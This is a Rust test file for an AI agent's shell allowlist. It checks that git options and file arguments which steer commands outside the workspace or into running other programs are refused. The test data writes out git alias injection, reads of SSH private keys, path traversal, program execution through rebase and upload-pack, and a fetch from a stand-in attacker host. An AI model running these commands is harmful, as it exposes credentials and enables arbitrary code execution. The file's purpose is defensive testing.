//! Adversarial tests for allowlist mode: arguments that would steer an
//! allowed program out of the workspace, or into running another program.

use std::path::{Path, PathBuf};
use std::time::Duration;

use anvil_types::shell::split_command;
use serde_json::json;

use super::*;
use crate::provider::types::ToolCall;

/// Why `command` is refused in `root`, through the argument check alone.
fn refusal(root: &Path, command: &str) -> Option<String> {
    shell::argument_refusal(root, &split_command(command).expect("splits"))
}

/// A project folder and its canonical path.
fn project() -> (tempfile::TempDir, PathBuf) {
    let dir = tempfile::tempdir().expect("project");
    std::fs::write(dir.path().join("a.txt"), "inside\n").expect("write");
    let root = std::fs::canonicalize(dir.path()).expect("canonical");
    (dir, root)
}

#[test]
fn git_options_before_the_subcommand_are_refused() {
    let (_dir, root) = project();
    for command in [
        "git -c alias.x=!echo x",
        "git -c core.pager=less log",
        "git -calias.x=!sh x",
        "git --config-env=alias.x=E x",
        "git --config-env alias.x=E x",
        "git -C sub status",
        "git --git-dir=.git status",
        "git --work-tree=. status",
        "git --exec-path=. status",
        "git --namespace=x log",
        "git --super-prefix=x/ status",
        "git --attr-source=HEAD diff",
        "GIT.EXE -c alias.x=!echo x",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(
            reason.contains("before the subcommand"),
            "{command}: {reason}"
        );
    }
    for command in [
        "git status",
        "git --no-pager log -1",
        "git -P diff",
        "git --version",
        "git log -1 --oneline",
        "git diff --text",
        "git diff HEAD~1..HEAD",
        "git log --output-indicator-new=+",
        "git ls-files --others",
    ] {
        assert_eq!(refusal(&root, command), None, "{command}");
    }
}

#[test]
fn git_options_that_write_read_outside_or_run_programs_are_refused() {
    let (_dir, root) = project();
    for command in [
        "git log -1 --output=out.txt",
        "git log --output out.txt",
        "git log --outp=out.txt",
        "git diff --no-index a.txt b.txt",
        "git diff --no-i a.txt b.txt",
        "git diff --ext-diff",
        "git log -p --textconv",
        "git grep -O foo",
        "git grep -Oless foo",
        "git grep --open-files-in-pager=less foo",
        "git format-patch -o patches HEAD~1",
        "git archive -oout.zip HEAD",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("git option"), "{command}: {reason}");
    }
}

#[test]
fn arguments_that_reach_outside_the_workspace_are_refused_for_every_program() {
    let (_dir, root) = project();
    let outside = tempfile::tempdir().expect("outside");
    let out = std::fs::canonicalize(outside.path()).expect("canonical");
    let out = out.display().to_string();
    let out = out.strip_prefix(r"\\?\").unwrap_or(&out).to_owned();
    let mut refused = vec![
        "cat ../../secret".to_owned(),
        "cat sub/../../secret".to_owned(),
        "cat ~/.ssh/id_ed25519".to_owned(),
        "cat ~".to_owned(),
        format!("cat \"{out}\""),
        format!("cargo build \"--target-dir={out}\""),
        format!("cc \"-I{out}\" x.c"),
        "git diff --no-index ~/.ssh/id_ed25519 NUL".to_owned(),
        "env KEY=../../x run".to_owned(),
    ];
    refused.extend(
        [
            r"cat C:\Windows\win.ini",
            r"cat \\server\share\x",
            r"git log --output=C:\x",
            r"cat \Windows\win.ini",
        ]
        .map(str::to_owned),
    );
    for command in &refused {
        assert!(refusal(&root, command).is_some(), "{command} was allowed");
    }
    let shown = root.display().to_string();
    let inside = shown.strip_prefix(r"\\?\").unwrap_or(&shown).to_owned();
    for command in [
        "cat a.txt".to_owned(),
        "cat sub/../a.txt".to_owned(),
        format!("cat \"{inside}/a.txt\""),
        "cargo test -- --nocapture".to_owned(),
        "git log HEAD~1..HEAD".to_owned(),
        "cat NUL".to_owned(),
    ] {
        assert_eq!(refusal(&root, &command), None, "{command}");
    }
}

/// Whether git can be started here.
fn git_available() -> bool {
    std::process::Command::new("git")
        .arg("--version")
        .output()
        .is_ok_and(|out| out.status.success())
}

/// The allowlist `git *`: every git command matches it, so only the
/// argument checks stop one.
fn git_star() -> ShellAllowlist {
    ShellAllowlist::new(&["git *".to_owned()]).expect("pattern")
}

/// A registry whose shell tool allows `git *` and whose prompt says yes.
fn git_star_registry() -> ToolRegistry {
    let mut registry = ToolRegistry::with_builtins(Box::new(StaticPrompt(PromptAnswer::Yes)));
    registry.register(Box::new(ShellTool::new(git_star())));
    registry
}

#[tokio::test]
async fn under_git_star_an_alias_cannot_run_and_output_cannot_land_outside() {
    if !git_available() {
        return;
    }
    let (dir, _root) = project();
    let made = std::process::Command::new("git")
        .args(["init", "-q"])
        .current_dir(dir.path())
        .status()
        .expect("git runs");
    assert!(made.success());
    let outside = tempfile::tempdir().expect("outside");
    let target = outside.path().join("w.txt");
    let ctx = ToolContext::new(dir.path());
    let registry = git_star_registry();
    for command in [
        "git -c alias.x=!echo ALIAS-RAN x".to_owned(),
        "git -c alias.p=push p origin main".to_owned(),
        format!("git log -1 --format=x \"--output={}\"", target.display()),
        "git diff --no-index ~/.ssh/id_ed25519 NUL".to_owned(),
    ] {
        let call = ToolCall {
            id: "a1".to_owned(),
            name: "shell".to_owned(),
            arguments_json: json!({ "command": command }).to_string(),
        };
        let run = registry.execute(&call, &ctx).await;
        assert!(run.result.is_error, "{command}: {}", run.result.content);
        assert!(
            !run.result.content.contains("ALIAS-RAN"),
            "{command}: {}",
            run.result.content
        );
    }
    assert!(!target.exists(), "git wrote outside the workspace");
}

#[tokio::test]
async fn the_one_function_that_starts_commands_refuses_steering_arguments_itself() {
    let (dir, _root) = project();
    let ctx = ToolContext::new(dir.path());
    let list = ShellAllowlist::new(&["git *".to_owned(), "cat *".to_owned()]).expect("patterns");
    for command in ["git -c alias.x=!echo ALIAS-RAN x", "cat ../../secret"] {
        let run = shell::run_command(&list, &ctx, command, Duration::from_secs(20)).await;
        let error = run.expect_err(command);
        assert_eq!(error.kind(), std::io::ErrorKind::InvalidInput, "{command}");
    }
}

#[test]
fn git_runs_only_listed_subcommands_and_none_that_starts_a_program() {
    let (_dir, root) = project();
    for command in [
        "git rebase --exec calc.exe HEAD~1",
        "git rebase -x calc.exe main",
        "git bisect run calc.exe",
        "git submodule foreach calc.exe",
        "git fetch --upload-pack=calc.exe .",
        "git ls-remote --upload-pack=calc.exe .",
        "git difftool -x calc.exe",
        "git difftool --extcmd=calc.exe",
        "git filter-branch --tree-filter calc.exe",
        "git archive --remote=. --exec=calc.exe HEAD",
        "git config core.pager calc.exe",
        "git worktree add w",
        "git fetch http://evil.example/x",
        "git push origin main",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("git"), "{command}: {reason}");
    }
    for command in [
        "git commit -S -m x",
        "git commit --gpg-sign=key -m x",
        "git commit -e -m x",
        "git commit --patch",
        "git add -p",
        "git add --interactive",
        "git add -e a.txt",
        "git checkout -p",
        "git restore --patch a.txt",
        "git stash -p",
        "git branch --edit-description",
        "git cat-file --filters HEAD:a.txt",
        "git show --textconv HEAD:a.txt",
        "git tag v1",
        "git tag -a v1 -m x",
        "git tag -s v1",
        "git tag -d v1",
        "git tag -l -d v1",
        "git log --exec=x",
        "git diff --extcmd=x",
    ] {
        let reason = refusal(&root, command).unwrap_or_else(|| panic!("{command} allowed"));
        assert!(reason.contains("git"), "{command}: {reason}");
    }
    for command in [
        "git status --short",
        "git diff --stat",
        "git log -p -S needle",
        "git show HEAD",
        "git rev-parse HEAD",
        "git ls-files",
        "git blame a.txt",
        "git branch -a",
        "git add a.txt",
        "git commit -m message",
        "git restore a.txt",
        "git switch -c topic",
        "git checkout main",
        "git stash list",
        "git merge-base main HEAD",
        "git describe --tags",
        "git shortlog -sn",
        "git cat-file -p HEAD",
        "git grep -n needle",
        "git tag",
        "git tag -l v*",
        "git tag --list",
        "git --version",
    ] {
        assert_eq!(refusal(&root, command), None, "{command}");
    }
}
